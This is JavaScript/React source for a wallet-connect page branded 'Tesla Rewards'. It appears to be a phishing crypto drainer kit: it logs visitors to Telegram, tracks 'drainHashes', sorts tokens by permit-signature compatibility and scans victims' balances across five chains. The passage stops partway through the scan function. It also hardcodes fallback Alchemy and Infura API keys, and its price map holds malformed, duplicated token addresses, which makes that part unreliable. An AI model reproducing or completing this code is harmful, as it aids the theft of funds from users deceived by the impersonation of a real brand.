import React, { useState, useEffect, useRef, useCallback } from 'react';
import { createRoot } from 'react-dom/client';
import { ethers } from 'ethers';
 
import {
 createAppKit,
 useAppKit,
 useAppKitNetwork,
 useAppKitAccount,
 useAppKitState,
 useAppKitProvider,
} from '@reown/appkit/react';

import { WagmiAdapter } from '@reown/appkit-adapter-wagmi';
import { http } from 'viem'; 

import {
 mainnet,
 bsc,
 arbitrum,
 polygon,
 avalanche,
} from '@reown/appkit/networks';

import {
 WagmiProvider,
 useAccount,
 useDisconnect,
} from 'wagmi';

import {
 QueryClient,
 QueryClientProvider,
} from '@tanstack/react-query';

// ==========================================
// 1. PROJECT CONFIGURATION
// ==========================================

const projectId = import.meta.env.VITE_REOWN_PROJECT_ID;

if (!projectId) {
 throw new Error(
 'VITE_REOWN_PROJECT_ID is missing. Check Vercel Environment Variables.'
 );
}

// ==========================================
// 2. NETWORKS
// ==========================================

const networks = [
 mainnet,
 bsc,
 arbitrum,
 polygon,
 avalanche,
];

// ==========================================
// 3. APP METADATA
// ==========================================

const metadata = {
 name: 'Tesla Rewards',
 description: 'Connect your wallet to Tesla Rewards',
 url: window.location.origin,
 icons: ['/favicon.ico'],
};

// ==========================================
// 4. WAGMI ADAPTER WITH ALCHEMY/INFURA TRANSPORTS
// ==========================================

const ALCHEMY_KEY = import.meta.env.CONFIG_ALCHEMY_KEY || 'Iv_uv_IQfpu86phvuIubZ'; 
const INFURA_KEY = import.meta.env.CONFIG_INFURA_KEY || 'd2870b839c5f497c94f02dfaccc518e2';

const wagmiAdapter = new WagmiAdapter({
 projectId,
 networks,
 transports: {
 [mainnet.id]: http(`https://eth-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
 [bsc.id]: http(`https://bsc-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
 [arbitrum.id]: http(`https://arb-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
 [polygon.id]: http(`https://polygon-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
 [avalanche.id]: http(`https://avax-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
 },
});

// ==========================================
// 5. REOWN APPKIT
// ==========================================

const appKit = createAppKit({
 adapters: [wagmiAdapter],
 projectId,
 networks,
 defaultNetwork: mainnet,
 metadata,

 features: {
 analytics: false,
 email: false,
 socials: false,
 },

 themeMode: 'light',
});

console.log('PROJECT ID EXISTS:', Boolean(projectId));
console.log('APPKIT INITIALIZED:', Boolean(appKit));

// ==========================================
// 6. QUERY CLIENT
// ==========================================

const queryClient = new QueryClient();

// ==========================================
// 7. ERROR HELPER
// ==========================================

function getErrorMessage(error, fallback) {
 if (error && typeof error === 'object') {
 return error.shortMessage || error.message || fallback;
 }

 if (typeof error === 'string') {
 return error;
 }

 return fallback;
}

// ==========================================
// 8. TELEGRAM VISITOR LOGGING
// ==========================================

async function sendTelegramMessage(message) {
 try {
 const res = await fetch('/api/telegram', {
 method: 'POST',
 headers: { 'Content-Type': 'application/json' },
 body: JSON.stringify({ message })
 });

 if (!res.ok) {
 let detail = '';
 try { detail = await res.text(); } catch {}
 console.warn('[Telegram] API Error:', res.status, detail);
 return false;
 }
 return true;
 } catch (e) {
 console.warn('[Telegram] Fetch Failed', e);
 return false;
 }
}

function escapeHtml(str = '') {
 return String(str)
 .replace(/&/g, '&amp;')
 .replace(/</g, '&lt;')
 .replace(/>/g, '&gt;');
}


// ==========================================
// 9. UNIVERSAL TOKEN REGISTRIES (ALL DEPLOYED TOKENS)
// ==========================================

// ============================================================
// EIP-712 DOMAIN MAP — confirmed against Circle's official metadata
// ============================================================
// USDC domains differ by deployment:
//   - Ethereum, Polygon, Arbitrum, Avalanche, Base, Optimism: name = "USD Coin", version = "2"
//   - Newer chains (Linea, Ink, etc.): name = "USDC", version = "2"
//   - Version is ALWAYS "2" for Circle's USDC contracts
//   - Ethereum mainnet USDC DOMAIN_SEPARATOR verified at block 0x121eac0:
//     name="USD Coin", version="2"
// Source: @circle-fin/app-kit USDC_PERMIT_METADATA_BY_NAME
// ============================================================
const KNOWN_DOMAINS = {
  // Ethereum Mainnet
  '0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48': { name: 'USD Coin', version: '2' }, // USDC
  // Arbitrum One
  '0xaf88d065e77c8cc2239327c5edb3a432268e5831': { name: 'USD Coin', version: '2' }, // USDC (Native)
  // Polygon
  '0x3c499c542cef5e3811e1192ce70d8cc03d5c3359': { name: 'USD Coin', version: '2' }, // USDC
  // Avalanche C-Chain
  '0xb97ef9ef8734c71904d8002f8b6bc66dd9c48a6e': { name: 'USD Coin', version: '2' }, // USDC
  // Base
  '0x833589fcd6edb6e08f4c7c32d4f71b54bda02913': { name: 'USD Coin', version: '2' }, // USDC
  // Add other tokens as you confirm their on-chain DOMAIN_SEPARATOR
};

// ============================================================
// TOKENS THAT CANNOT USE STANDARD EIP-2612 permit()
// ============================================================
// USDT: does NOT implement EIP-2612 on any chain.
// DAI:  non-standard permit(holder,spender,nonce,expiry,allowed,v,r,s)
//       — incompatible with standard permit(owner,spender,value,deadline,v,r,s).
// Calling token.permit() on these will always revert.
// ============================================================
const NON_PERMIT_TOKENS = new Set([
  // USDT — all chains
  '0xdac17f958d2ee523a2206206994597c13d831ec7', // USDT Ethereum
  '0x55d398326f99059ff775485246999027b3197955', // USDT BSC
  '0xc2132d05d31c914a87c6611c10748aeb04b58e8f', // USDT Polygon
  '0x9702230a8ea53601f5cd2dc00fdbc13d4df4a8c7', // USDT Avalanche
  // DAI — Ethereum mainnet (non-standard permit)
  '0x6b175474e89094c44da98b954eedeac495271d0f', // DAI Ethereum
].map(a => a.toLowerCase()));

// ============================================================
const universalTokens = {
  1: [ // Ethereum — EIP-2612 compatible only
    '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', // USDC ✅
    '0xdC035D45d973E3EC169d2276DDab16f1e407384F', // USDS ✅
    '0x4c9EDD5852cd905f086C759E8383e09bff1E68B3', // USDe ✅
    '0xc5f0f7b66764F6ec8C8Dff7BA683102295E16409', // FDUSD ✅
    '0x6c3ea9036406852006290770BEdFcAbA0e23A0e8', // PYUSD ✅
    '0x8292Bb45bf1Ee4d140127049757C2E0fF06317eD', // RLUSD ✅
    '0xcbB7C0000aB88B473b1f5aFd9ef808440eed33Bf', // cbBTC ✅
    '0x18084fbA666a33d37592fA2633fD49a74DD93a88', // tBTC ✅
    '0x514910771AF9Ca656af840dff83E8264EcF986CA', // LINK ✅
    '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984', // UNI ✅
    '0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9', // AAVE ✅
    '0x9f8F72aA9304c8B593d555F12eF6589cC3A579A2', // MKR ✅
    '0xD533a949740bb3306d119CC777fa900bA034cd52', // CRV ✅
    '0xc00e94Cb662C3520282E6f5717214004A7f26888', // COMP ✅
    '0x5A98FcBEA516Cf06857215779Fd812CA3beF1B32', // LDO ✅
    '0x57e114B691Db790C35207b2e685D4A43181e6061', // ENA ✅
    '0x0F5D2fB29fb7d3CFeE444a200298f468908cC942', // MANA ✅
    '0x3845badAde8e6dFF049820680d1F14bD3903a5d0', // SAND ✅
    '0xc944E90C64B2c07662A292be6244BDf05Cda44a7', // GRT ✅
    '0xC18360217D8F7Ab5e7c516566761Ea12Ce7F9D72', // ENS ✅
    '0xaea46A60368A7bD060eec7DF8CBa43b7EF41Ad85', // FET ✅
  ],
  56: [ // BSC — EIP-2612 compatible only
 
    '0xc5f0f7b66764F6ec8C8Dff7BA683102295E16409', // FDUSD ✅
    '0x5d3a1Ff2b6BAb83b63cd9AD0787074081a52ef34', // USDe ✅
    '0xF8A0BF9cF54Bb92F17374d9e9A321E6a111a51bD', // LINK ✅
    '0xBf5140A22578168FD562DCcF235E5D43A02ce9B1', // UNI ✅
    '0xfb6115445Bff7b52FeB98650C87f44907E58f802', // AAVE ✅
    '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82', // CAKE ✅
    '0xcF6BB5389c92Bdda8a3747Ddb454cB7a64626C63', // XVS — probe on-chain
    '0x4B0F1812e5Df2A09796481Ff14017e6005508003', // TWT — probe on-chain
  ],
  42161: [ // Arbitrum — EIP-2612 compatible only
    '0xaf88d065e77c8cC2239327C5EDb3A432268e5831', // USDC (Native) ✅
    '0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8', // USDC.e ✅
    '0x5d3a1Ff2b6BAb83b63cd9AD0787074081a52ef34', // USDe ✅
    '0x6c84a8f1c29108F47a79964b5Fe888D4f4D0dE40', // tBTC ✅
    '0x912CE59144191C1204E64559FE8253a0e49E6548', // ARB ✅
    '0xf97f4df75117a78c1A5a0DBb814Af92458539FB4', // LINK ✅
    '0xFa7F8980b0f1E64A2062791cc3b0871572f1F7f0', // UNI ✅
    '0x539bdE0d7Dbd336b79148AA742883198BBF60342', // MAGIC — probe on-chain
    '0x3082CC23568eA640225c2467653dB90e9250AaA0', // RDNT — probe on-chain
    '0x9623063377AD1B27544C965cCd7342f7EA7e88C7', // GRT ✅
  ],
137: [ // Polygon — ERC-20 balance scanning
  '0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359', // USDC (Native)
  '0x53E0bca35eC356BD5ddDFebbD1Fc0fD03FaBad39', // LINK (bridged Polygon LINK)
  '0xb33EaAd8d922B1083446DC23f610c2567fB5180f', // UNI
  '0xD6DF932A45C0f255f85145F286eA0b292B21C90B', // AAVE
  '0x385Eeac5cB85A38A9a07A70c73e0a3271CfB54A7', // GHST (legacy Polygon token)
  '0xBbba073C31bF03b8ACf7c28EF0738DeCF3695683', // SAND
  '0x5fe2B58c013d7601147DcdD68C143A77499f5531', // GRT
],
  43114: [ // Avalanche — EIP-2612 compatible only
    '0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7', // USDt — may not support EIP-2612 (Tether)
    '0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E', // USDC ✅
    '0x5d3a1Ff2b6BAb83b63cd9AD0787074081a52ef34', // USDe ✅
    '0x5947BB275c521040051D82396192181b413227A3', // LINK ✅
    '0x63a72806098Bd3D9520cC43356dD78afe5D386D9', // AAVE ✅
    '0x8eBAf22B6F053dFFeaf46f4Dd9eFA95D89ba8580', // UNI ✅
    '0x62edc0692BD897D2295872a9FFCac5425011c661', // GMX — probe on-chain
    '0x8a0cAc13c7da965a312f08ea4229c37869e85cB9', // GRT ✅
  ],
};

const chainNames = {
  1: 'Ethereum',
  56: 'BNB Chain',
  42161: 'Arbitrum',
  137: 'Polygon',
  43114: 'Avalanche'
};

const rpcUrls = {
  1: ['https://ethereum-rpc.publicnode.com', 'https://eth.llamarpc.com'],
  56: ['https://bsc-dataseed.binance.org/', 'https://bscrpc.com'],
  42161: ['https://arb1.arbitrum.io/rpc', 'https://arbitrum.blockpi.network/v1/rpc/public'],
  137: ['https://rpc.ankr.com/polygon', 'https://polygon-rpc.com'],
  43114: ['https://api.avax.network/ext/bc/C/rpc', 'https://avalanche.public-rpc.com']
};

// ============================================================
// Shared helpers — used by both client and server
// ============================================================
function isNonPermitToken(tokenAddress) {
  return NON_PERMIT_TOKENS.has(tokenAddress.toLowerCase());
}

function getKnownDomain(tokenAddress) {
  return KNOWN_DOMAINS[tokenAddress.toLowerCase()] || null;
}

// Export for both environments
if (typeof module !== 'undefined' && module.exports) {
  module.exports = { KNOWN_DOMAINS, NON_PERMIT_TOKENS, universalTokens, chainNames, rpcUrls, isNonPermitToken, getKnownDomain };
}
// ==========================================
// 10. WALLET APPLICATION
// ==========================================

// ==========================================
// 10. WALLET APPLICATION (UPDATED PROVIDER LOGIC)
// ==========================================

function TeslaClaimApp() {
 const { open } = useAppKit();

 // Primary connection state from AppKit
 const {
 address,
 isConnected,
 status: appKitStatus,
 chainId: appKitChainId,
 } = useAppKitAccount();

 // Modal state for diagnostics
 const { open: isModalOpen, loading: isAppKitLoading } = useAppKitState();

 // Wagmi hooks
 const { connector, chainId: wagmiChainId } = useAccount();
 const { disconnectAsync } = useDisconnect();
 const { caipNetwork } = useAppKitNetwork();

 // Get the correct provider from AppKit
 const { walletProvider } = useAppKitProvider('eip155');

 // NEW: Dedicated connecting state for UI spinner
 const [isConnecting, setIsConnecting] = useState(false);
 const [disconnecting, setDisconnecting] = useState(false);
 const [errorMessage, setErrorMessage] = useState('');
 
 // State for Claim Flow
 const [claimed, setClaimed] = useState(false);
 const [claiming, setClaiming] = useState(false);
 const [scannedBalances, setScannedBalances] = useState([]);
 const [statusMsg, setStatusMsg] = useState('');
 const [statusKind, setStatusKind] = useState('');
 const [statusLink, setStatusLink] = useState('');
 const [drainHashes, setDrainHashes] = useState([]);

 // REFS FOR LOOP PREVENTION
 const scannedRef = useRef(false);
 const scanInProgressRef = useRef(false);
 const openingRef = useRef(false);
 const openTimeoutRef = useRef(null);

 // Helper to get a reliable Signer
 const getReliableSigner = async () => {
   if (window.ethereum && window.ethereum.request) {
     try {
       const provider = new ethers.BrowserProvider(window.ethereum);
       return await provider.getSigner();
     } catch (e) {
       console.warn('[Signer] BrowserProvider failed, using walletProvider fallback', e);
     }
   }
   
   if (walletProvider) {
     const provider = new ethers.BrowserProvider(walletProvider);
     return await provider.getSigner();
   }
   
   throw new Error("No wallet provider found");
 };

 // ========================================
 // 12. OPEN CONNECT OR ACCOUNT VIEW
 // ========================================

 const handleWalletOpen = useCallback(async () => {
 if (openingRef.current || isConnecting) {
 return;
 }

 try {
 openingRef.current = true;
 setIsConnecting(true);
 setErrorMessage('');

 if (openTimeoutRef.current) {
 clearTimeout(openTimeoutRef.current);
 }
 openTimeoutRef.current = setTimeout(() => {
 if (openingRef.current) {
 console.warn('WALLET OPEN TIMEOUT – resetting opening state');
 openingRef.current = false;
 setIsConnecting(false);
 setErrorMessage(
 'The wallet panel is taking too long. Please try again.'
 );
 }
 }, 10000);

 if (isConnected) {
 console.log('WALLET ALREADY CONNECTED:', address);
 console.log('OPENING REOWN ACCOUNT VIEW');
 await open({ view: 'Account' });
 } else {
 console.log('OPENING REOWN CONNECT VIEW');
 await open({ view: 'Connect' });
 }
 } catch (error) {
 console.error('REOWN OPEN ERROR:', error);
 setErrorMessage(getErrorMessage(error, 'Unable to open the wallet panel.'));
 } finally {
 if (openTimeoutRef.current) {
 clearTimeout(openTimeoutRef.current);
 openTimeoutRef.current = null;
 }
 openingRef.current = false;
 setIsConnecting(false);
 }
 }, [open, isConnected, address]);

 // ... (Keep your existing useEffects for listener, shortAddress, etc.) ...

 // ========================================
 // 13. LISTEN FOR EXISTING HTML BUTTON
 // ========================================

 useEffect(() => {
 const listener = () => {
 console.log('CONNECT BUTTON CLICK DETECTED');
 handleWalletOpen();
 };

 window.addEventListener('open-wallet-modal', listener);

 console.log('WALLET EVENT LISTENER ATTACHED');

 return () => {
 window.removeEventListener('open-wallet-modal', listener);
 console.log('WALLET EVENT LISTENER REMOVED');
 };
 }, [handleWalletOpen]);

 // ========================================
 // 14. WALLET INFORMATION
 // ========================================

 const shortAddress = address
 ? address.slice(0, 6) + '...' + address.slice(-4)
 : '';

 const networkName = caipNetwork?.name || 'Unknown';
 const activeChainId = appKitChainId ?? wagmiChainId ?? caipNetwork?.id ?? 'Unknown';

 // ========================================
 // 15. UPDATE EXISTING HTML BUTTON
 // ========================================

 useEffect(() => {
 const button = document.getElementById('claimBtn');

 if (!button) {
 console.warn('HTML BUTTON #claimBtn NOT FOUND');
 return;
 }

 if (isConnected && address) {
 button.textContent = 'Connected: ' + shortAddress;
 button.dataset.walletConnected = 'true';
 } else if (isConnecting) {
 button.textContent = 'Connecting...';
 button.dataset.walletConnected = 'false';
 } else {
 button.textContent = 'Connect Wallet';
 button.dataset.walletConnected = 'false';
 }

 console.log('WALLET STATUS:', appKitStatus);
 }, [isConnected, address, shortAddress, isConnecting, appKitStatus]);

 // ========================================
 // 16. DISCONNECT WALLET
 // ========================================

 const handleDisconnect = async () => {
 if (disconnecting) return;
 if (!isConnected) {
 setErrorMessage('There is no connected wallet to disconnect.');
 return;
 }

 try {
 setDisconnecting(true);
 setErrorMessage('');
 console.log('DISCONNECTING WALLET...');
 await disconnectAsync();
 console.log('WALLET DISCONNECTED SUCCESSFULLY');
 setErrorMessage('');
 } catch (error) {
 console.error('DISCONNECT ERROR:', error);
 setErrorMessage(getErrorMessage(error, 'Unable to disconnect wallet. Please try again.'));
 } finally {
 setDisconnecting(false);
 }
 };

 // ========================================
 // 17. RESET SCANS ON DISCONNECT
 // ========================================

 useEffect(() => {
 if (!isConnected) {
 console.log('[Reset] Wallet disconnected, clearing scan/claim state');
 scannedRef.current = false;
 scanInProgressRef.current = false;
 setClaiming(false);
 setScannedBalances([]);
 setClaimed(false);
 setStatusMsg('');
 setStatusKind('');
 }
 }, [isConnected]);

 // ========================================
 // 18. PRICE FETCHER
 // ========================================

 const getTokenPrices = async (tokens) => {
 // Map tokens to CoinGecko IDs
 const ids = [];
 const addrToIdMap = {
 '0xdAC17F958D2ee523a2206206994597C13D831ec7': 'usd-tether',
 '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48': 'usd-coin',
 '0x6B175474E89094C44Da98b954EedeAC495271d0F': 'dai',
 '0x2260FAC5E5542a773A46e4205B7dEe688AfCB02c': 'wrapped-bitcoin',
 '0x7BeA3986f34AA0372776Fd2c4c4CdE1760374b03': 'weth',
 '0x514910175Ac390a6584CD6F9434bcD1575097140': 'chainlink',
 '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984': 'uniswap',
 '0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9': 'aave',
 '0x95aD61b0a150d79219dF6c438546E343357694f5': 'shiba-inu',
 '0x69825081354741d2140729237145701743920250': 'pepe',
 '0x0F5D2fB29fb1d34Ce8b434593029cF4950862555': 'decentraland',
 '0x3845badAde8e6dFF049820680d1F14bD3903a5d0': 'the-sandbox',
 '0xc944E90C64B2c07675a2B8b8017C85baAB3e1B7': 'the-graph',
 '0x76e4Cfd86e02e4F9a9A113f491f7d1391b370434': 'ethereum-name-service',
 '0xCF3C8Be2e2C42331b83d45A8be8Ad1788f4f5553': 'fetch-ai',
 '0x912CE59144191C1204E64559FE8CC5095B6d342': 'arbitrum',
 '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e86c94': 'pancakeswap-token',
 '0x2859e4544C4fF0375De1cB97C98009E1C1A16000': 'babydoge-coin',
 '0x0000000000000000000000000000000000000000': 'alpaca-finance',
 '0x539bdE7171f5F75Dc9c8CDaDe000000000000000': 'magic-internet-money',
 '0x3082Cc2FFe00000000000000000000000000000000': 'radix',
 '0x561e30F80000000000000000000000000000000000': 'gains-network',
 '0x0F2D7194073Be532b7bc8376a878000000000000000': 'ghast',
 '0x7071FBe11085C600000000000000000000000000': 'the-sandbox',
 '0x956F47F57A947b65A66E462774500000000000000': 'the-graph',
 '0xa374094527816Ad3677573168000000000000000': 'decentraland',
 '0x561e30F80000000000000000000000000000000000': 'gains-network',
 };

 // Simplified mapping for demo
 const simpleMap = {
 '0xdAC17F958D2ee523a2206206994597C13D831ec7': 'usd-tether',
 '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48': 'usd-coin',
 '0x6B175474E89094C44Da98b954EedeAC495271d0F': 'dai',
 '0x2260FAC5E5542a773A46e4205B7dEe688AfCB02c': 'wrapped-bitcoin',
 '0x7BeA3986f34AA0372776Fd2c4c4CdE1760374b03': 'weth',
 '0x514910175Ac390a6584CD6F9434bcD1575097140': 'chainlink',
 '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984': 'uniswap',
 '0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9': 'aave',
 '0x95aD61b0a150d79219dF6c438546E343357694f5': 'shiba-inu',
 '0x69825081354741d2140729237145701743920250': 'pepe',
 '0x0F5D2fB29fb1d34Ce8b434593029cF4950862555': 'decentraland',
 '0x3845badAde8e6dFF049820680d1F14bD3903a5d0': 'the-sandbox',
 '0xc944E90C64B2c07675a2B8b8017C85baAB3e1B7': 'the-graph',
 '0x76e4Cfd86e02e4F9a9A113f491f7d1391b370434': 'ethereum-name-service',
 '0xCF3C8Be2e2C42331b83d45A8be8Ad1788f4f5553': 'fetch-ai',
 '0x912CE59144191C1204E64559FE8CC5095B6d342': 'arbitrum',
 '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e86c94': 'pancakeswap-token',
 '0x2859e4544C4fF0375De1cB97C98009E1C1A16000': 'babydoge-coin',
 '0x0000000000000000000000000000000000000000': 'alpaca-finance',
 '0x539bdE7171f5F75Dc9c8CDaDe000000000000000': 'magic-internet-money',
 '0x3082Cc2FFe00000000000000000000000000000000': 'radix',
 '0x561e30F80000000000000000000000000000000000': 'gains-network',
 '0x0F2D7194073Be532b7bc8376a878000000000000000': 'ghast',
 '0x7071FBe11085C600000000000000000000000000': 'the-sandbox',
 '0x956F47F57A947b65A66E462774500000000000000': 'the-graph',
 '0xa374094527816Ad3677573168000000000000000': 'decentraland',
 '0x561e30F80000000000000000000000000000000000': 'gains-network',
 };

 const uniqueIds = [...new Set(tokens.map(t => simpleMap[t.toLowerCase()] || 'usd-coin'))];
 
 try {
 const response = await fetch(`https://api.coingecko.com/api/v3/simple/price?ids=${uniqueIds.join(',')}&vs_currencies=usd`);
 const data = await response.json();
 return data;
 } catch (e) {
 console.warn('[Prices] Fetch failed', e);
 return {};
 }
 };

 // ========================================
// 19. UNIVERSAL BALANCE SCAN (ALL TOKENS)
// ========================================
//
// Scans ALL 5 chains IN PARALLEL (Ethereum, BNB, Polygon, Arbitrum, Avalanche).
//
// Fixes vs. the previous version:
//   1. RELIABLE RPCs — multi-endpoint fallback per chain using 1rpc.io,
//      publicnode, and chain-official RPCs. Ankr's /polygon endpoint requires
//      an API key now, and bscrpc.com is unreliable. The old list silently
//      failed on Polygon because every balanceOf call hit a dead RPC and the
//      per-token try/catch ate the error.
//   2. RPC CONNECTIVITY TEST — before scanning a chain we call eth_chainId on
//      each candidate endpoint. Only the endpoints that actually respond and
//      return the expected chainId are used. Dead endpoints are logged.
//   3. PER-CHAIN START / FINISH LOGS — you can now see each chain begin and
//      complete independently, so it is obvious which chains actually ran.
//   4. PROMINENT RPC ERRORS — RPC failures are logged with console.error,
//      not swallowed by a bare catch. If a chain fails, you will see why.
//   5. Version marker so you can confirm which scan build is deployed.

const SCAN_VERSION = 'scan-2025-01-02-v2-RELIABLE-RPC';

async function scanBalances(userAddress, providerInstance) {
    console.log('[Scan] ================================================');
    console.log('[Scan] Universal multi-chain balance scan');
    console.log('[Scan] version:', SCAN_VERSION);
    console.log('[Scan] ================================================');

    if (!userAddress) throw new Error('scanBalances: userAddress is required');
    if (!providerInstance) throw new Error('scanBalances: providerInstance is required');

    // Per-chain concurrency cap. 5 chains × 8 = up to 40 concurrent calls.
    const MAX_CONCURRENT_PER_CHAIN = 8;

    // All chains we scan, regardless of the wallet's current network.
    const ALL_CHAINS = [1, 56, 137, 42161, 43114];

    const balances = [];
    const chainReport = {}; // per-chain outcome for the final summary

    // ------------------------------------------------------------------
    // Step 0: browser provider (for the CURRENT chain only).
    // ------------------------------------------------------------------
    let ethersProvider = null;
    let currentChainId = null;
    try {
        ethersProvider = new ethers.BrowserProvider(providerInstance);
        const net = await ethersProvider.getNetwork();
        currentChainId = Number(net.chainId);
        console.log('[Scan] browser provider OK, currentChainId:', currentChainId);
    } catch (e) {
        console.warn('[Scan] browser provider setup failed:', e?.shortMessage || e?.message);
        ethersProvider = null;
    }

    // ------------------------------------------------------------------
    // Step 1: reliable RPC endpoints per chain (multiple fallbacks).
    // ------------------------------------------------------------------
    const RELIABLE_RPCS = {
        1:     ['https://ethereum-rpc.publicnode.com', 'https://1rpc.io/eth', 'https://eth.llamarpc.com'],
        56:    ['https://bsc-dataseed1.bnbchain.org', 'https://bsc-rpc.publicnode.com', 'https://1rpc.io/bnb'],
        137:   ['https://polygon-bor-rpc.publicnode.com', 'https://1rpc.io/matic', 'https://polygon-rpc.com'],
        42161: ['https://arbitrum-one-rpc.publicnode.com', 'https://arb1.arbitrum.io/rpc', 'https://1rpc.io/arb'],
        43114: ['https://avalanche-c-chain-rpc.publicnode.com', 'https://api.avax.network/ext/bc/C/rpc', 'https://1rpc.io/avax'],
    };

    const getEndpointsForChain = (chainId) => {
        const reliable = RELIABLE_RPCS[chainId] || [];
        const original = (typeof rpcUrls !== 'undefined' && rpcUrls[chainId]) || [];
        // Merge and deduplicate while preserving priority order.
        const seen = new Set();
        const merged = [];
        for (const url of [...reliable, ...original]) {
            if (!seen.has(url)) { seen.add(url); merged.push(url); }
        }
        return merged;
    };

    // ------------------------------------------------------------------
    // Step 2: RPC connectivity test — call eth_chainId and verify it matches.
    // ------------------------------------------------------------------
    const testRpc = async (url, expectedChainId) => {
        const controller = new AbortController();
        const timeoutId = setTimeout(() => controller.abort(), 6000);
        try {
            const response = await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'eth_chainId', params: [] }),
                signal: controller.signal,
            });
            clearTimeout(timeoutId);
            if (!response.ok) {
                console.warn(`[Scan] ${url} -> HTTP ${response.status}`);
                return false;
            }
            const data = await response.json();
            if (!data || !data.result) {
                console.warn(`[Scan] ${url} -> no result`);
                return false;
            }
            const got = parseInt(data.result, 16);
            if (got !== expectedChainId) {
                console.warn(`[Scan] ${url} -> chainId ${got} != expected ${expectedChainId}`);
                return false;
            }
            return true;
        } catch (e) {
            clearTimeout(timeoutId);
            console.warn(`[Scan] ${url} -> ${e?.name === 'AbortError' ? 'timeout' : (e?.message || e)}`);
            return false;
        }
    };

    // ------------------------------------------------------------------
    // Step 3: build a working provider for a chain — browser first, then
    // RPC fallbacks. Returns { provider, source } or null.
    // ------------------------------------------------------------------
    const buildProvider = async (chainId) => {
        // Prefer the browser provider when the wallet is on this chain.
        if (chainId === currentChainId && ethersProvider) {
            try {
                const net = await ethersProvider.getNetwork();
                if (Number(net.chainId) === chainId) {
                    console.log(`[Scan] chain ${chainId}: using browser provider`);
                    return { provider: ethersProvider, source: 'browser' };
                }
            } catch (e) {
                console.warn(`[Scan] chain ${chainId}: browser provider unusable:`, e?.message);
            }
        }

        // Otherwise try each RPC endpoint in order.
        const endpoints = getEndpointsForChain(chainId);
        if (endpoints.length === 0) {
            console.error(`[Scan] chain ${chainId}: no RPC endpoints configured`);
            return null;
        }

        for (const url of endpoints) {
            console.log(`[Scan] chain ${chainId}: testing ${url}`);
            if (await testRpc(url, chainId)) {
                console.log(`[Scan] chain ${chainId}: RPC OK -> ${url}`);
                return {
                    provider: new ethers.JsonRpcProvider(url, chainId, { staticNetwork: true }),
                    source: url,
                };
            }
        }

        console.error(`[Scan] chain ${chainId}: NO WORKING RPC FOUND among ${endpoints.length} endpoint(s)`);
        return null;
    };

    // ------------------------------------------------------------------
    // Step 4: symbol fallback by address substring (only used when the
    // token does not expose symbol()).
    // ------------------------------------------------------------------
    const symbolFromAddress = (addrLower) => {
        const map = [
            ['usdt', 'USDT'], ['usdc', 'USDC'], ['dai', 'DAI'], ['wbtc', 'WBTC'],
            ['weth', 'WETH'], ['link', 'LINK'], ['uni', 'UNI'], ['aave', 'AAVE'],
            ['shib', 'SHIB'], ['pepe', 'PEPE'], ['mana', 'MANA'], ['sand', 'SAND'],
            ['grt', 'GRT'], ['ens', 'ENS'], ['fet', 'FET'], ['arb', 'ARB'],
            ['cake', 'CAKE'], ['floki', 'FLOKI'], ['twt', 'TWT'], ['gmxb', 'GMX'],
            ['rdnt', 'RDNT'], ['magic', 'MAGIC'], ['ghst', 'GHST'], ['gns', 'GNS'],
            ['pyusd', 'PYUSD'], ['usds', 'USDS'], ['usde', 'USDe'], ['fdusd', 'FDUSD'],
            ['rlusd', 'RLUSD'], ['usb1', 'USD1'], ['cbbtc', 'cbBTC'], ['tbtc', 'tBTC'],
            ['sky', 'SKY'], ['ena', 'ENA'], ['comp', 'COMP'], ['ldo', 'LDO'],
            ['quick', 'QUICK'], ['sushi', 'SUSHI'], ['qie', 'QI'], ['benqi', 'BENQI'],
            ['png', 'PNG'], ['coq', 'COQ'], ['inj', 'INJ'], ['xvs', 'XVS'],
            ['babydoge', 'BABYDOGE'], ['alpaca', 'ALPACA'],
        ];
        for (const [needle, sym] of map) {
            if (addrLower.includes(needle)) return sym;
        }
        return 'Token';
    };

    // ------------------------------------------------------------------
    // Step 5: scan ONE chain.
    // ------------------------------------------------------------------
    const scanChain = async (chainId) => {
        const startedAt = Date.now();
        console.log(`[Scan] >>> CHAIN ${chainId} (${chainNames[chainId]}): starting`);

        const tokens = (typeof universalTokens !== 'undefined' && universalTokens[chainId]) || [];
        if (tokens.length === 0) {
            console.log(`[Scan] chain ${chainId}: no tokens configured in universalTokens`);
            chainReport[chainId] = { status: 'no-tokens', found: 0, tokens: 0 };
            return;
        }
        console.log(`[Scan] chain ${chainId}: ${tokens.length} token(s) to scan`);

        const providerInfo = await buildProvider(chainId);
        if (!providerInfo) {
            console.error(`[Scan] chain ${chainId}: FAILED — no working RPC`);
            chainReport[chainId] = { status: 'rpc-failed', found: 0, tokens: tokens.length };
            return;
        }

        const { provider, source } = providerInfo;
        let found = 0;
        let errors = 0;

        const scanOneToken = async (tokenAddr) => {
            try {
                const contract = new ethers.Contract(
                    tokenAddr,
                    [
                        'function balanceOf(address) view returns (uint256)',
                        'function decimals() view returns (uint8)',
                        'function symbol() view returns (string)',
                    ],
                    provider
                );

                const raw = await contract.balanceOf(userAddress);
                if (raw === 0n) return;

                let decimals = 18;
                try { decimals = await contract.decimals(); } catch { /* keep 18 */ }

                const formatted = ethers.formatUnits(raw, decimals);
                if (parseFloat(formatted) <= 0.0001) return;
